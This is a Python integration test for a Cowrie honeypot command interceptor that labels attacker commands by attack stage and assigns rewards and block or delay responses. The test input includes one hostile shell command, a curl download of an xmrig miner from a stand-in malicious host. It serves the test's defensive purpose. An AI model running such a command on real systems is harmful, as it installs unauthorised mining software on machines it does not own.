"""
Integration tests for QCowrieInterceptor & Cowrie Command Hook.
"""

import pytest

from q_cowrie.constants import (
    AttackState,
    AttackAction,
    ResponseMode,
)
from q_cowrie.q_cowrie_plugin import QCowrieInterceptor


@pytest.fixture
def interceptor():
    return QCowrieInterceptor(
        online_learning=True,
        online_alpha=0.05,
        enable_real_delays=False
    )


def test_session_lifecycle(interceptor):
    sess_id = "test_session_1"
    src_ip = "192.168.1.50"

    # Step 1: Recon command
    mode1, out1, meta1 = interceptor.intercept_command(sess_id, "uname -a", src_ip)
    assert meta1["state"] == "S0_RECONNAISSANCE"
    assert meta1["reward"] == 2.0

    # Step 2: Malicious Miner Download
    mode2, out2, meta2 = interceptor.intercept_command(sess_id, "curl -O http://miner.darknet.org/xmrig", src_ip)
    assert meta2["state"] == "S6_COMMAND_AND_CONTROL"
    assert meta2["reward"] == 5.0
    assert mode2 in (ResponseMode.BLOCK, ResponseMode.DELAY)

    # Step 3: Check Session Total Reward
    session = interceptor.get_or_create_session(sess_id)
    assert session.total_reward == 7.0
    assert len(session.command_history) == 2

    # Step 4: End session
    summary = interceptor.end_session(sess_id)
    assert summary is not None
    assert summary["total_commands"] == 2
    assert summary["total_reward"] == 7.0
